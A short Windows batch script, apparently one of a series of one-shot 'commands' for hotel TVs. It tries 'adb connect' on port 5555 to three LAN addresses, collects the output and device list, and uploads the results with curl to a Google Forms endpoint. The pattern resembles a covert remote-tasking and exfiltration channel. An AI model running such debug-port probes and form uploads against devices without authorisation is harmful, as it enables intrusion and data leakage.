@echo off
rem Komanda dlya TV Siti Centra. Menyaetsya - vypolnyaetsya odin raz. Versiya: 38
rem v38 (02.12.2026): LAN rabotaet, TV 19/22/58 otvechayut na ping, a TLS-connect padaet. Probuem adb connect na :5555 (adb tcpip) k otvechayushchim TV. Tolko podklyuchenie.
setlocal enabledelayedexpansion
cd /d C:\hoteltv
set "A=platform-tools\adb.exe"
set "F=https://docs.google.com/forms/d/e/1FAIpQLSfXzkDXmGLQtI09w-_gq9A0RSOpuXFn2ERCkWprVoqvEYPPQw/formResponse"
(echo city connect5555 %date% %time%) > c5.txt
for %%i in (19 22 58) do start "" /b cmd /c "%A% connect 192.168.0.%%i:5555 > c5_%%i.txt 2>&1"
ping -n 14 127.0.0.1 >nul
for %%i in (19 22 58) do (echo --- .%%i: >> c5.txt & if exist c5_%%i.txt type c5_%%i.txt >> c5.txt)
start "" /b cmd /c "%A% devices -l > nd.txt 2>&1"
ping -n 6 127.0.0.1 >nul
echo --- devices: >> c5.txt
type nd.txt >> c5.txt
curl -s --max-time 30 -o nul --data-urlencode "entry.1026545154@c5.txt" "%F%"
endlocal
goto :eof
